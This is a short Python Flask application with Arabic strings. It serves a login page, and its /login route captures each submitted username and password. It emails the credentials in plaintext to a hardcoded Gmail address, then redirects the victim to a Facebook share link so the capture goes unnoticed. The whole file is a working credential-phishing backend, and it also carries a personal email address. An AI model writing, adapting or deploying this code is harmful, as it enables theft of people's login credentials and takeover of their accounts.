from flask import Flask, request, redirect
import smtplib
from email.mime.text import MIMEText

app = Flask(__name__)

EMAIL_ADDRESS = "osama5526@gmail.com"
EMAIL_PASSWORD = "كلمة_مرور_التطبيق_من_جوجل"

def send_email(subject, body):
    msg = MIMEText(body, 'plain', 'utf-8')
    msg['Subject'] = subject
    msg['From'] = EMAIL_ADDRESS
    msg['To'] = EMAIL_ADDRESS

    with smtplib.SMTP_SSL('smtp.gmail.com', 465) as smtp:
        smtp.login(EMAIL_ADDRESS, EMAIL_PASSWORD)
        smtp.send_message(msg)

@app.route('/')
def home():
    return open('index.html', encoding='utf-8').read()

@app.route('/login', methods=['POST'])
def login():
    username = request.form['username']
    password = request.form['password']

    message = f"🆕 تسجيل دخول جديد:\n\nاسم المستخدم: {username}\nكلمة المرور: {password}"
    send_email("📩 بيانات تسجيل جديدة", message)

    # هنا بنعمل إعادة توجيه للرابط اللي تختاره
    return redirect("https://www.facebook.com/share/v/1DnnCkhvkN/", code=302)

if __name__ == '__main__':
    app.run(debug=True, host='0.0.0.0')
